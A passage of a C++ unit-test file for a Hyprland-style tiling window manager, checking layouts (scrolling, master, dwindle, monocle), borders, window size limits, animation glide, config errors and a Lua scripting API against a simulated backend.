    CHECK(r.w(7).workspace == 8 && r.active(0) == 8 && r.f() == 7);
    r.be.cursor = {300, 200};
    r.open(8, "pop");
    CHECK(r.w(8).target.cx() == 300 && r.w(8).target.y == 200);
    r.d("workspace", "3");
    r.open(9, "a"); r.open(10, "b");
    CHECK(r.w(9).target.x == 12 && std::abs(r.w(10).target.x - r.w(9).target.right() - 12) < 1.01);
    r.d("workspace", "4");
    CHECK(r.be.execs.back() == "kitty --title a,b");
    r.d("workspace", "5"); // opens on its own monitor
    CHECK(r.active(1) == 5 && r.active(0) == 4 && r.wm.focusedMonitor()->id == 1);
    r.d("focusmonitor", "eDP-1");
    r.open(11, "boss"); r.open(12, "worker"); r.open(13, "loner");
    CHECK(r.wm.groupOf(r.w(11)).size() == 2 && r.w(12).group == r.w(11).group && !r.w(13).group);
    CHECK(r.d("setprop", "class:loner max_size 100 100") == "ok" && r.w(13).maxSize.first == 100);
    r.wm.quitting();
    CHECK(r.be.execs.back() == "bye");
    CHECK(evaluate("(a+2)*3-50%", 10, {{"a", 1}}) == std::optional<double>(4));
    CHECK(!evaluate("a+", 10, {{"a", 1}}));

    auto err = [](const char* line) { TempConfig f(line); Config c(f.file); return c.load().size(); };
    CHECK(err("windowrule = flaot, class:a") == 1);
    CHECK(err("windowrule = match:class a, flaot on") == 1);
    CHECK(err("workspace = 1, nonsense:3") == 1);
    CHECK(err("windowrule = noblur, class:a") == 0);
}

static bool at(const Window& w, double x, double y, double ww, double h) { return w.target.near(Box{x, y, ww, h}, 1.5); }

static void testScrolling() {
    Rig r("general:layout = scrolling\nworkspace = 3, layout:master, layoutopt:orientation:right\nworkspace = 4, layoutopt:direction:down\nwindowrule = scrolling_width 0.8, match:class wide\n");
    CHECK(r.c.errors().empty());
    r.open(1);
    CHECK(at(r.w(1), 0, 0, 1000, 800)); // full screen when alone
    r.open(2);
    CHECK(at(r.w(1), 0, 0, 500, 800) && at(r.w(2), 500, 0, 500, 800));
    r.open(3);
    CHECK(at(r.w(2), 0, 0, 500, 800) && at(r.w(3), 500, 0, 500, 800) && r.w(1).away);
    CHECK(r.w(1).target.right() <= 2); // just past the edge
    r.d("movefocus", "l");
    CHECK(r.f() == 2 && r.w(1).away); // still in view
    r.d("movefocus", "l");
    CHECK(r.f() == 1 && at(r.w(1), 0, 0, 500, 800) && r.w(3).away && !r.w(1).away);
    r.d("movefocus", "l"); // wraps around
    CHECK(r.f() == 3 && at(r.w(3), 500, 0, 500, 800));
    CHECK(r.d("layoutmsg", "focus r") == "ok" && r.f() == 1);
    CHECK(r.d("layoutmsg", "colresize +conf") == "ok" && at(r.w(1), 0, 0, 667, 800));
    CHECK(r.d("layoutmsg", "colresize 0.5") == "ok" && at(r.w(1), 0, 0, 500, 800));
    // into the next column and out
    r.be.cursor = {100, 700};
    r.d("movewindow", "r");
    CHECK(at(r.w(2), 0, 0, 500, 400) && at(r.w(1), 0, 400, 500, 400) && at(r.w(3), 500, 0, 500, 800));
    r.d("movewindow", "u");
    CHECK(at(r.w(1), 0, 0, 500, 400));
    r.d("resizeactive", "0 80");
    CHECK(at(r.w(1), 0, 0, 500, 480) && at(r.w(2), 0, 480, 500, 320));
    CHECK(r.d("layoutmsg", "promote") == "ok" && at(r.w(2), 0, 0, 500, 800) && at(r.w(1), 500, 0, 500, 800) && r.w(3).away);
    CHECK(r.d("layoutmsg", "swapcol l") == "ok" && at(r.w(1), 0, 0, 500, 800) && at(r.w(2), 500, 0, 500, 800));
    CHECK(r.d("layoutmsg", "fit all") == "ok" && at(r.w(1), 0, 0, 333, 800) && at(r.w(3), 667, 0, 333, 800));
    CHECK(r.d("layoutmsg", "consume") == "ok" && at(r.w(2), 167, 400, 333, 400));
    CHECK(r.d("layoutmsg", "expel") == "ok");
    CHECK(r.d("layoutmsg", "nonsense") != "ok");
    r.d("layoutmsg", "colresize all 0.5");
    // closing
    r.wm.windowClosed(3);
    CHECK(!r.w(1).away && !r.w(2).away);
    r.open(9, "wide");
    CHECK(std::abs(r.w(9).target.w - 800) < 2 && r.w(9).target.right() <= 1001);
    // minimum size gets a wider column
    r.wm.windowClosed(9);
    r.d("focuswindow", "address:0x1");
    r.wm.windowRefused(1, 700, 0);
    CHECK(std::abs(r.w(1).target.w - 700) < 2 && (r.w(2).away || r.w(2).target.x >= r.w(1).target.right() - 1 || r.w(2).target.right() <= r.w(1).target.x + 1));

    // layout per workspace
    r.d("workspace", "3");
    r.open(11); r.open(12);
    CHECK(at(r.w(11), 450, 0, 550, 800) && at(r.w(12), 0, 0, 450, 800));
    r.d("workspace", "4");
    r.open(21); r.open(22); r.open(23);
    CHECK(at(r.w(22), 0, 0, 1000, 400) && at(r.w(23), 0, 400, 1000, 400) && r.w(21).away);
    // switching layouts
    r.c.keyword("general:layout", "dwindle");
    r.wm.retileAll();
    CHECK(!r.w(21).away && r.w(21).target.w * r.w(21).target.h + r.w(22).target.w * r.w(22).target.h + r.w(23).target.w * r.w(23).target.h > 799000);

    // cut off next to a monitor
    Rig two("general:layout = scrolling\nscrolling:column_width = 0.6\n", 2);
    two.open(1); two.open(2);
    CHECK(at(two.w(2), 400, 0, 600, 800) && at(two.w(1), -200, 0, 600, 800)); // nothing on the left
    two.d("focuswindow", "address:0x1");
    CHECK(at(two.w(1), 0, 0, 600, 800) && at(two.w(2), 600, 0, 400, 800)); // monitor on the right
    two.open(3); two.d("focuswindow", "address:0x1");
    for (WindowID id : {1, 2, 3}) CHECK(two.w(id).away || two.w(id).target.right() <= 1001);
    CHECK(two.w(2).away || two.w(3).away);
    two.d("movefocus", "l");
    CHECK(two.w(two.f()).workspace == two.w(1).workspace);
}

// looping around with the mouse resting on the screen
static void testLoop() {
    Rig r("general:layout = scrolling\nscrolling:column_width = 0.5\ninput:follow_mouse = 1\n");
    for (WindowID id = 1; id <= 4; ++id) r.open(id);
    r.d("movefocus", "r");
    CHECK(r.f() == 1 && at(r.w(1), 0, 0, 500, 800) && at(r.w(2), 500, 0, 500, 800));
    r.be.frames[2] = {100, 0, 500, 800}; // still sliding
    r.wm.handleHover(700, 400);
    CHECK(r.f() == 1);
    r.be.frames[2] = {500, 0, 500, 800};
    r.wm.handleHover(701, 400);
    CHECK(r.f() == 2);
    r.d("movefocus", "l");
    r.d("movefocus", "l");
    CHECK(r.f() == 4 && at(r.w(4), 500, 0, 500, 800) && at(r.w(3), 0, 0, 500, 800));
}

// columns move as one and never cross each other
static void testStrip() {
    for (const int monitors : {1, 2}) {
        Rig r("general:layout = scrolling\nscrolling:column_width = 0.333\nscrolling:focus_fit_method = 1\n", monitors);
        for (WindowID id = 1; id <= 7; ++id) r.open(id);
        for (const char* how : {"move -col", "move -col", "move -col", "move -col", "move +col", "move -2000", "move 2000", "move -col"}) {
            r.be.calls.clear();
            r.d("layoutmsg", how);
            std::map<WindowID, Strip> on;
            for (auto& [changes, spec] : r.be.calls) for (auto& c : changes) if (c.strip) on[c.id] = *c.strip;
            if (on.empty()) continue;
            CHECK(on.size() == 7); // the ones out of view too
            const double by = on[1].to.x - on[1].from.x;
            for (auto& [id, s] : on) {
                if (monitors == 1) CHECK(std::abs(s.to.x - s.from.x - by) <= 2);
                CHECK(s.at(s.to).near(r.w(id).target, 1) || r.w(id).away);
            }
            for (double t = 0; t <= 1.1; t += 0.02) {
                double end = -1e9;
                for (auto& [id, s] : on) {
                    const Box b = s.at(lerp(s.from, s.to, t));
                    CHECK(b.right() >= 1 && b.x <= 999); // macos wants a bit on screen
                    if (b.y > 700 || std::min(b.right(), 1000.0) - std::max(b.x, 0.0) < 3) continue;
                    CHECK(b.x >= end - 2);
                    end = b.right();
                }
            }
        }
    }
}

// apps that stay smaller than their tile
static void testLimits() {
    Rig r("general:layout = scrolling\nscrolling:column_width = 0.6\nscrolling:focus_fit_method = 1\n");
    auto limit = [&](Rig& on, WindowID id, double w, double h) { const Box t = on.w(id).target; on.wm.windowLimited(id, t, Box{t.x, t.y, std::min(t.w, w), std::min(t.h, h)}); };
    r.open(1);
    limit(r, 1, 300, 900);
    CHECK(at(r.w(1), 350, 0, 300, 800)); // alone in the middle
    r.open(2);
    CHECK(at(r.w(1), 50, 0, 300, 800) && at(r.w(2), 350, 0, 600, 800)); // right next to it
    r.open(3);
    limit(r, 3, 300, 900);
    CHECK(at(r.w(3), 700, 0, 300, 800) && at(r.w(2), 100, 0, 600, 800)); // no gap past the end
    r.wm.windowLimited(2, Box{0, 0, 5, 5}, Box{0, 0, 100, 100}); // an old answer
    r.wm.windowLimited(2, r.w(2).target, Box{100, 0, 580, 780});  // only rounding
    CHECK(r.w(2).target.w == 600);
    // another row height means another size
    r.d("focuswindow", "address:0x3");
    r.d("layoutmsg", "consume_or_expel prev");
    CHECK(r.w(3).target.w == 600 && r.w(3).target.h == 400);
    limit(r, 3, 150, 900);
    CHECK(r.w(3).target.w == 150 && std::abs(r.w(3).target.cx() - r.w(2).target.cx()) < 2 && r.w(2).target.w == 600);
    // it got bigger by itself
    r.d("focuswindow", "address:0x1");
    const Box b = r.w(1).target;
    r.wm.windowFrameChanged(1, Box{b.x, b.y, 500, 300}, true);
    CHECK(r.w(1).target.w == 600);
    // a simulator is too tall and too narrow and may hang off the edge
    Rig s("general:layout = scrolling\nscrolling:column_width = 0.6\n");
    for (WindowID id : {1, 2, 3}) s.open(id);
    s.d("focuswindow", "address:0x1");
    CHECK(s.w(2).target.right() > 1000);
    const Box t = s.w(2).target, real{t.x, t.y, 260, 811};
    s.wm.windowSettled(2, Box{t.x, t.y, 260, 811});
    s.wm.windowLimited(2, s.w(2).target, real, true);
    CHECK(s.w(2).target.w == 260 && s.w(2).target.x == s.w(1).target.right());
    s.wm.windowSettled(2, real);
    CHECK(s.w(2).target.w == 260);
    s.d("focuswindow", "address:0x3");
    CHECK(std::abs(s.w(3).target.x - s.w(2).target.right()) < 2);
    Rig d("");
    d.open(1); d.open(2);
    limit(d, 1, 300, 400);
    CHECK(at(d.w(1), 100, 200, 300, 400) && at(d.w(2), 500, 0, 500, 800));
}

// a new target halfway keeps the speed
static void testGlide() {
    const Glide g = Glide::from(4, 0.1, 800, 600);
    NEAR(g.at(0), 0);
    CHECK(std::abs(g.at(1) - 3.9) < 0.1 && g.at(g.ms) == 0 && g.ms <= 240);
    double most = 0;
    for (double t = 0; t < 600; ++t) most = std::max(most, g.at(t));
    CHECK(most <= 401);
    CHECK(Glide::from(1, 5, 800, 600).at(50) == 0);   // already faster
    CHECK(Glide::from(-3, 5, 800, 600).at(20) < 0);   // turns around smoothly
    CHECK(Glide::from(0, 0.1, 800, 600).at(20) == 0); // from rest
}

static void testMonocle() {
    Rig r("general:layout = monocle\nworkspace = w[tv1], gapsout:20\n");
    r.open(1); r.open(2); r.open(3);
    for (WindowID id : {1, 2, 3}) CHECK(at(r.w(id), 20, 20, 960, 760));
    CHECK(r.d("layoutmsg", "cyclenext") == "ok" && r.f() == 1);
    CHECK(r.d("layoutmsg", "cycleprev") == "ok" && r.f() == 3);
    CHECK(r.d("cyclenext", "prev tiled") == "ok" && r.f() == 2);
    r.d("movewindow", "l");
    CHECK(at(r.w(2), 20, 20, 960, 760));
    CHECK(r.d("layoutmsg", "mfact 1") != "ok");
}

static void testLayoutMessages() {
    Rig r("");
    CHECK(r.d("layoutmsg", "preselect") != "ok");
    r.open(1);
    r.d("layoutmsg", "preselect u");
    r.open(2);
    CHECK(at(r.w(2), 0, 0, 1000, 400) && at(r.w(1), 0, 400, 1000, 400));
    r.open(3); // back to normal
    CHECK(at(r.w(2), 0, 0, 500, 400) && at(r.w(3), 500, 0, 500, 400));
    CHECK(r.d("splitratio", "+0.2") == "ok" && at(r.w(2), 0, 0, 600, 400));
    CHECK(r.d("splitratio", "exact 1") == "ok" && at(r.w(2), 0, 0, 500, 400));
    CHECK(r.d("layoutmsg", "splitratio 0.5 exact") == "ok" && at(r.w(2), 0, 0, 250, 400));
    CHECK(r.d("layoutmsg", "splitratio x") != "ok");
    r.d("splitratio", "exact 1");
    CHECK(r.d("layoutmsg", "rotatesplit") == "ok" && at(r.w(2), 0, 0, 1000, 200) && at(r.w(3), 0, 200, 1000, 200));
    CHECK(r.d("layoutmsg", "rotatesplit -90") == "ok" && at(r.w(2), 0, 0, 500, 400));
    CHECK(r.d("layoutmsg", "movetoroot") == "ok" && r.w(3).target.w * r.w(3).target.h > 390000);
    Rig s("dwindle:smart_split = true\n");
    s.open(1);
    s.be.cursor = {500, 20};
    s.open(2);
    CHECK(at(s.w(2), 0, 0, 1000, 400));
    Rig a("layout:single_window_aspect_ratio = 1 1\n");
    a.open(1);
    CHECK(at(a.w(1), 100, 0, 800, 800) || a.w(1).target.w == 1000);
    a.c.keyword("layout:single_window_aspect_ratio", "3 4");
    a.wm.retileAll();
    CHECK(at(a.w(1), 200, 0, 600, 800));
    a.open(2);
    CHECK(at(a.w(1), 0, 0, 500, 800));

    Rig m("general:layout = master\nmaster:mfact = 0.5\n");
    for (WindowID i : {1, 2, 3, 4}) m.open(i);
    m.d("focuswindow", "address:0x3");
    CHECK(m.d("layoutmsg", "focusmaster previous") == "ok" && m.f() == 1);
    CHECK(m.d("layoutmsg", "focusmaster previous") == "ok" && m.f() == 3);
    CHECK(m.d("layoutmsg", "swapwithmaster child") == "ok" && m.f() == 1 && at(m.w(3), 0, 0, 500, 800));
    CHECK(m.d("layoutmsg", "swapwithmaster master") == "ok" && m.f() == 1 && at(m.w(1), 0, 0, 500, 800));
    CHECK(m.d("layoutmsg", "swapwithmaster ignoremaster") == "ok" && at(m.w(1), 0, 0, 500, 800));
    m.d("focuswindow", "address:0x4");
    CHECK(m.d("layoutmsg", "addmaster") == "ok" && at(m.w(4), 0, 400, 500, 400) && at(m.w(1), 0, 0, 500, 400));
    CHECK(m.d("layoutmsg", "removemaster") == "ok" && at(m.w(1), 0, 0, 500, 800));
    CHECK(m.d("layoutmsg", "cyclenext noloop") == "ok");
    CHECK(m.d("layoutmsg", "orientationcenter") == "ok" && at(m.w(1), 250, 0, 500, 800));
    int left = 0, right = 0;
    for (WindowID i : {2, 3, 4}) (m.w(i).target.x < 1 ? left : right)++;
    CHECK(left == 2 && right == 1); // left first
    CHECK(m.d("layoutmsg", "orientationcycle left top") == "ok" && m.w(1).target.x < 1);
    m.d("focuswindow", "address:0x1");
    m.d("layoutmsg", "orientationleft");
    CHECK(m.d("layoutmsg", "rollnext") == "ok" && m.w(m.f()).target.w == 500 && m.f() != 1);
    CHECK(m.d("layoutmsg", "rollprev") == "ok" && m.f() == 1);
    // focus after closing
    m.wm.windowClosed(1);
    CHECK(m.f() && m.w(m.f()).target.x < 1);
}

static void testBorders() {
    CHECK(parseColor("rgba(33ccffee)") == 0xee33ccffu && parseColor("rgb(33ccff)") == 0xff33ccffu && parseColor("0x66ffff00") == 0x66ffff00u);
    CHECK(parseColor("rgba(51, 204, 255, 0.5)") == 0x8033ccffu && parseColor("4284045657") == 0xff595959u && !parseColor("blue") && !parseColor("rgb(12)"));
    CHECK((parseGradient("rgba(33ccffee) rgba(0, 255, 153, 1) 45deg") == Gradient{{0xee33ccff, 0xff00ff99}, 45}));
    Rig r("general:border_size = 3\ngeneral:col.active_border = rgb(ff0000) rgb(00ff00) 90deg\ngeneral:col.inactive_border = rgb(0000ff)\ngroup:col.border_active = rgb(aaaaaa)\n"
          "windowrule = border_size 0, match:class plain\nwindowrule = border_color rgb(010101) rgb(020202), match:class two\nworkspace = 5, border:false\n");
    auto line = [&](WindowID id) -> const Border* { for (auto& b : r.be.borders) if (b.id == id) return &b; return nullptr; };
    r.open(1);
    r.open(2);
    CHECK(r.be.borders.size() == 2 && line(1)->size == 3);
    CHECK((line(2)->color == Gradient{{0xffff0000, 0xff00ff00}, 90}) && line(1)->color.colors == std::vector<uint32_t>{0xff0000ff});
    r.d("movefocus", "l");
    CHECK(line(1)->color.angle == 90 && line(2)->color.colors.size() == 1);
    r.open(3, "plain");
    CHECK(!line(3) && line(1));
    r.open(4, "two");
    CHECK(line(4)->color.colors == std::vector<uint32_t>{0xff010101});
    r.d("movefocus", "l");
    CHECK(line(4)->color.colors == std::vector<uint32_t>{0xff020202});
    r.d("focuswindow", "address:0x1");
    r.d("fullscreen", "0");
    CHECK(!line(1)); // no border when alone
    r.d("fullscreen", "0");
    r.d("togglegroup");
    CHECK(line(1)->color.colors == std::vector<uint32_t>{0xffaaaaaa});
    r.d("togglegroup");
    r.d("movetoworkspacesilent", "5");
    CHECK(!line(1));
    r.d("workspace", "5");
    CHECK(r.be.borders.empty()); // nothing here
    r.d("workspace", "1");
    r.wm.windowClosed(2);
    CHECK(!line(2) && line(4));
    r.open(6, "com.apple.iphonesimulator");
    CHECK(!line(6) && line(4)); // draws its own frame
    r.d("setprop", "address:0x6 border_size 2");
    CHECK(line(6));
    r.c.keyword("hyprcider:borders", "0");
    r.wm.retileAll();
    CHECK(r.be.borders.empty());
}

// the lua api
static void testLuaApi() {
    const std::string head = "hl.config({ general = { gaps_in = 0, gaps_out = 0, border_size = 0 }, animations = { enabled = false }, dwindle = { force_split = 2 } })\n";
    Rig r(head + R"(
seen = {}
local function note(...) local t = {} for _, v in ipairs({...}) do t[#t + 1] = tostring(v) end seen[#seen + 1] = table.concat(t, " ") end
hl.on("window.open", function(w) note("open", w.class, w.workspace.id) end)
hl.on("window.close", function(w) note("close", w.class, w.mapped) end)
hl.on("window.active", function(w, why) note("active", w and w.address, why) end)
hl.on("window.move_to_workspace", function(w, ws) note("moved", w.address, ws.name) end)
hl.on("window.fullscreen", function(w) note("full", w.address, w.fullscreen) end)
hl.on("window.update_state", function(w, c) note("state", c.float) end)
hl.on("workspace.active", function(ws) note("ws", ws.name) end)
hl.on("workspace.removed", function(ws) note("gone", ws.name) end)
hl.on("keybinds.submap", function(s) note("submap", s) end)
hl.on("config.unload", function() print("unload") end)
hl.on("hyprland.start", function() note("start") end)
hl.on("input.keyboard.key", function(c, t, s) if c == 24 then note("key", c, s) end end)
once = hl.on("window.open", function() once:remove(); note("once") end)
ticks, tocks = 0, 0
tick = hl.timer(function() ticks = ticks + 1 end, { timeout = 100, type = "repeat" })
hl.timer(function() tocks = tocks + 1 end, { timeout = 50, type = "oneshot" })
hl.bind("SUPER + T", function() return { ok = true, pass_event = true } end)
key = hl.bind("SUPER + Y", function() note("y") end, { description = "why" })
hl.bind("SUPER + J + K", function() note("chord") end)
hl.bind("SUPER + W", hl.dsp.window.close({ window = "class:beta" }))
hl.bind("SUPER + U", function() while true do end end)
rule = hl.window_rule({ match = { class = "gamma" }, float = true, enabled = false })
)", 2, "hyprland.lua");
    for (auto& e : r.c.errors()) std::fprintf(stderr, "  %s\n", e.c_str());
    CHECK(r.c.errors().empty());
    auto lua = [&](const std::string& code) { auto e = r.c.evalLua(code); if (e != "ok") std::fprintf(stderr, "  %s\n    -> %s\n", code.c_str(), e.c_str()); return e == "ok"; };
    auto is = [&](const std::string& expr) { return lua("assert(" + expr + ")"); };
    auto has = [&](const std::string& what) { return lua("(function() for _, v in ipairs(seen) do if v == '" + what + "' then return true end end error(table.concat(seen, ', ')) end)()"); };
    r.wm.startup();
    CHECK(has("start"));
    r.be.runTimers();
    CHECK(is("ticks == 1 and tocks == 1"));
    r.be.runTimers();
    CHECK(is("ticks == 2 and tocks == 1 and tick:is_enabled()"));
    CHECK(lua("tick:set_enabled(false)"));
    r.be.runTimers();
    r.be.runTimers();
    CHECK(is("ticks == 2 and not tick:is_enabled()"));

    r.open(1, "alpha", "one");
    r.open(2, "beta", "two");
    r.open(3, "gamma", "three");
    r.be.runTimers();
    CHECK(has("open alpha 1") && has("once") && has("active 0x3 0"));
    CHECK(is("select(2, table.concat(seen, ','):gsub('once', '')) == 1")); // removed itself
    CHECK(is("#hl.get_windows() == 3 and #hl.get_windows({ class = 'beta' }) == 1 and #hl.get_windows({ floating = true }) == 0"));
    CHECK(is("hl.get_window('class:beta').title == 'two' and hl.get_window('class:nope') == nil"));
    CHECK(is("hl.get_active_window() == hl.get_window('address:0x3') and hl.get_active_window().active"));
    CHECK(is("hl.get_last_window().class == 'beta' and hl.get_last_window().focus_history_id == 1"));
    CHECK(is("hl.get_window('class:alpha').at.x == 0 and hl.get_window('class:alpha').size.y == 800"));
    CHECK(is("hl.get_active_workspace().id == 1 and hl.get_active_workspace().windows == 3 and hl.get_active_workspace().tiled_layout == 'dwindle'"));
    CHECK(is("#hl.get_workspaces() == 2 and #hl.get_workspace(1):get_windows() == 3 and hl.get_workspace(9) == nil"));
    CHECK(is("#hl.get_monitors() == 2 and hl.get_monitor('DP-1').id == 1 and hl.get_active_monitor().focused and hl.get_monitor_at(1500, 5).name == 'DP-1'"));
    CHECK(is("hl.get_monitor('DP-1').active_workspace.name == '2' and hl.get_monitor('DP-1').size.width == 1000"));
    CHECK(is("tostring(hl.get_window('class:beta')):find('HL.Window') and tostring(hl.get_workspace(1)):find('HL.Workspace')"));
    r.be.cursor = {1200, 40};
    CHECK(is("hl.get_cursor_pos().x == 1200 and hl.get_monitor_at_cursor().name == 'DP-1'"));

    // dispatchers
    CHECK(lua("hl.dispatch(hl.dsp.window.float({ window = hl.get_window('class:alpha'), action = 'on' }))"));
    CHECK(r.w(1).floating && !r.w(3).floating && r.f() == 3);
    CHECK(lua("hl.dispatch(hl.dsp.window.move({ window = 'class:alpha', x = 50, y = 60 }))"));
    CHECK(r.w(1).floatBox.x == 50 && r.w(1).floatBox.y == 60);
    CHECK(lua("hl.dispatch(hl.dsp.window.resize({ window = 'class:alpha', x = 300, y = 200 }))"));
    CHECK(r.w(1).floatBox.w == 300 && r.w(1).floatBox.h == 200);
    CHECK(lua("hl.dispatch(hl.dsp.window.pin({ window = 'class:alpha', action = 'on' }))") && r.w(1).pinned);
    CHECK(lua("hl.dispatch(hl.dsp.window.pin({ window = 'class:alpha', action = 'on' }))") && r.w(1).pinned);
    CHECK(lua("hl.dispatch(hl.dsp.window.pin({ window = 'class:alpha', action = 'off' }))") && !r.w(1).pinned);
    CHECK(lua("hl.dispatch(hl.dsp.window.float({ window = 'class:alpha', action = 'off' }))") && !r.w(1).floating);
    CHECK(lua("hl.dispatch(hl.dsp.window.fullscreen({ mode = 'maximized', action = 'set' }))") && r.w(3).fullscreen == 1);
    r.be.runTimers();
    CHECK(has("full 0x3 1"));
    CHECK(lua("hl.dispatch(hl.dsp.window.fullscreen_state({ internal = 1, client = 1, action = 'unset' }))") && r.w(3).fullscreen == 0);
    CHECK(lua("hl.dispatch(hl.dsp.window.tag({ tag = '+mine', window = 'class:beta' }))") && is("#hl.get_windows({ tag = 'mine' }) == 1"));
    CHECK(lua("hl.dispatch(hl.dsp.window.clear_tags({ window = 'class:beta' }))") && is("#hl.get_windows({ tag = 'mine' }) == 0"));
    const Box a = r.w(1).target, b = r.w(2).target;
    CHECK(lua("hl.dispatch(hl.dsp.window.swap({ window = 'class:alpha', target = hl.get_window('class:beta') }))"));
    CHECK(r.w(1).target == b && r.w(2).target == a);
    CHECK(lua("hl.dispatch(hl.dsp.window.move({ window = 'class:beta', workspace = hl.get_monitor('DP-1').active_workspace, follow = false }))") && r.w(2).workspace == 2);
    CHECK(lua("hl.dispatch(hl.dsp.window.move({ window = 'class:beta', monitor = 'eDP-1', follow = false }))") && r.w(2).workspace == 1);
    CHECK(lua("hl.dispatch(hl.dsp.window.kill({ window = 'class:beta' }))") && r.be.signals.back().first == 1002 && r.be.signals.back().second == SIGKILL);
    CHECK(is("hl.dispatch(hl.dsp.window.close({ window = 'class:nope' })).ok == false"));
    CHECK(is("hl.dispatch(hl.dsp.no_op()).ok"));
    CHECK(lua("hl.dispatch(hl.dsp.focus({ window = 'class:alpha' }))") && r.f() == 1);
    r.be.runTimers();
    CHECK(has("full 0x3 0") && has("state true") && has("moved 0x2 2"));
    // groups
    CHECK(lua("hl.dispatch(hl.dsp.group.toggle())") && is("hl.get_active_window().group.size == 1"));
    CHECK(is("hl.get_active_window().group:add('class:beta') and hl.get_active_window().group.size == 2"));
    CHECK(is("hl.get_workspace(1).groups == 1 and #hl.get_workspace(1):get_groups()[1].members == 2"));
    CHECK(lua("hl.dispatch(hl.dsp.group.lock({ action = 'on' }))") && is("hl.get_active_window().group.locked"));
    CHECK(lua("hl.dispatch(hl.dsp.group.lock({ action = 'off' }))") && is("hl.get_active_window().group:remove('class:beta')"));
    CHECK(lua("hl.dispatch(hl.dsp.group.toggle())") && r.w(1).group == 0);
    // workspaces
    CHECK(lua("hl.dispatch(hl.dsp.workspace.rename({ workspace = 1, name = 'code' }))") && is("hl.get_workspace(1).name == 'code'"));
    CHECK(lua("hl.dispatch(hl.dsp.workspace.change_id({ workspace = 1, id = 7 }))") && r.w(1).workspace == 7 && r.w(3).workspace == 7 && r.active() == 7);
    CHECK(is("hl.get_workspace(7).name == 'code' and hl.get_workspace(1) == nil"));
    CHECK(lua("hl.get_monitor(0):set_workspace(4)") && r.active() == 4);
    CHECK(lua("hl.get_monitor(0):set_special_workspace('box')") && is("hl.get_active_special_workspace().name == 'special:box'"));
    CHECK(lua("hl.get_monitor(0):set_special_workspace()") && is("hl.get_active_special_workspace() == nil"));
    CHECK(is("hl.get_last_workspace().id == 7"));
    CHECK(lua("hl.dispatch(hl.dsp.focus({ workspace = 7 }))"));
    r.be.runTimers();
    CHECK(has("ws 4") && has("gone 4"));

    // rules and binds
    CHECK(is("not rule:is_enabled()"));
    CHECK(lua("rule:set_enabled(true)") && is("rule:is_enabled()"));
    r.open(4, "gamma");
    CHECK(r.w(4).floating);
    CHECK(!r.wm.handleKey(MOD_SUPER, "t", true, false)); // passed on
    r.wm.handleKey(MOD_SUPER, "t", false, false);
    CHECK(r.wm.handleKey(MOD_SUPER, "y", true, false) && has("y"));
    r.wm.handleKey(MOD_SUPER, "y", false, false);
    CHECK(is("key.description == 'why' and key.modmask == 64 and key.key == 'y' and key.enabled"));
    CHECK(lua("key:set_enabled(false)") && !r.wm.handleKey(MOD_SUPER, "y", true, false));
    r.wm.handleKey(MOD_SUPER, "y", false, false);
    CHECK(lua("key:remove()") && is("key.description == nil"));
    r.wm.handleKey(MOD_SUPER, "j", true, false);
    CHECK(is("not table.concat(seen, ','):find('chord')") && is("hl.is_key_down('j') and not hl.is_key_down('k')"));
    CHECK(r.wm.handleKey(MOD_SUPER, "k", true, false) && has("chord"));
    r.wm.handleKey(MOD_SUPER, "k", false, false);
    r.wm.handleKey(MOD_SUPER, "j", false, false);
    CHECK(r.wm.handleKey(MOD_SUPER, "w", true, false) && r.be.closed.size() == 1 && r.be.closed[0] == 2);
    r.wm.handleKey(MOD_SUPER, "w", false, false);
    r.wm.handleKey(0, "q", true, false);
    r.be.runTimers();
    CHECK(has("key 24 1"));
    const auto start = std::chrono::steady_clock::now();
    CHECK(r.wm.handleKey(MOD_SUPER, "u", true, false)); // endless loop
    CHECK(std::chrono::steady_clock::now() - start < std::chrono::seconds(3));

    // notifications
    CHECK(lua("n = hl.notification.create({ text = 'hello', duration = 60000, icon = 'ok' })") && r.be.notes.back().ends_with("hello"));
    CHECK(is("n:is_alive() and n:get_text() == 'hello' and #hl.notification.get() == 1"));
    CHECK(lua("n:set_text('bye')") && r.be.notes.back().ends_with("bye"));
    CHECK(lua("n:dismiss()") && r.be.notes.back().empty() && is("not n:is_alive() and n:get_text() == nil"));

    // closed window
    CHECK(lua("old = hl.get_window('class:gamma')"));
    r.wm.windowClosed(3);
    r.wm.windowClosed(4);
    r.be.runTimers();
    CHECK(has("close gamma false") && is("old.class == nil and tostring(old) == 'HL.Window(expired)'"));

    // reload
    CHECK(lua("tick:set_enabled(true); marker = 1"));
    CHECK(lua("hl.dispatch(hl.dsp.reload_config())"));
    r.wm.flushPending();
    CHECK(is("marker == nil and ticks == 0"));
    r.be.runTimers();
    CHECK(is("ticks == 1"));

    // mistakes
    Rig bad("hl.bind('SUPER + A', nil)\nhl.on('window.nope', function() end)\nhl.dsp.window.move({ direction = 'sideways' })\nhl.bind('SUPER + B', hl.dsp.focus({ direction = 'left' }), { click = true, drag = true })\nhl.bind('SUPER + C', hl.dsp.no_op())\n", 1, "hyprland.lua");
    CHECK(bad.c.errors().size() == 4 && bad.c.binds().size() == 1);
    CHECK(bad.c.errors()[0].find(":1:") != std::string::npos && bad.c.errors()[2].find(":3:") != std::string::npos);
}

static void testChangesWhileRunning() {
    Rig r(R"(hl.config({ general = { gaps_in = 0, gaps_out = 0, border_size = 0 }, animations = { enabled = false }, dwindle = { force_split = 2 } })
hl.bind("SUPER + G", function() hl.config({ general = { gaps_out = 50 } }) end)
)", 1, "hyprland.lua");
    r.open(1); r.open(2); r.open(3);
    auto ctl = [&](const std::string& s) { return handleHyprCtl(r.wm, s, {}); };
    NEAR(r.w(1).target.w, 500);
    CHECK(ctl("eval hl.config({ general = { layout = 'monocle' } })") == "ok");
    NEAR(r.w(3).target.w, 1000);
    CHECK(ctl("eval hl.config({ general = { layout = 'master' } })") == "ok");
    NEAR(r.w(1).target.w + r.w(2).target.w, 1000);
    CHECK(r.wm.handleKey(MOD_SUPER, "g", true, false));
    NEAR(std::min({r.w(1).target.x, r.w(2).target.x, r.w(3).target.x}), 50);
    CHECK(ctl("eval hl.workspace_rule({ workspace = '1', gaps_out = 10 })") == "ok");
    NEAR(std::min({r.w(1).target.x, r.w(2).target.x, r.w(3).target.x}), 10);
    CHECK(ctl("eval hl.monitor({ output = 'eDP-1', reserved = { left = 100 } })") == "ok");
    NEAR(std::min({r.w(1).target.x, r.w(2).target.x, r.w(3).target.x}), 110);
}

// space for a bar
static void testReserve() {
    Rig r("monitor = eDP-1, addreserved, 40, 0, 0, 100\n", 2);
    auto ctl = [&](const std::string& s) { return handleHyprCtl(r.wm, s, {}); };
    const std::string me = std::to_string(getpid());
    auto second = [&] { return r.wm.monitors()[1].usable; };
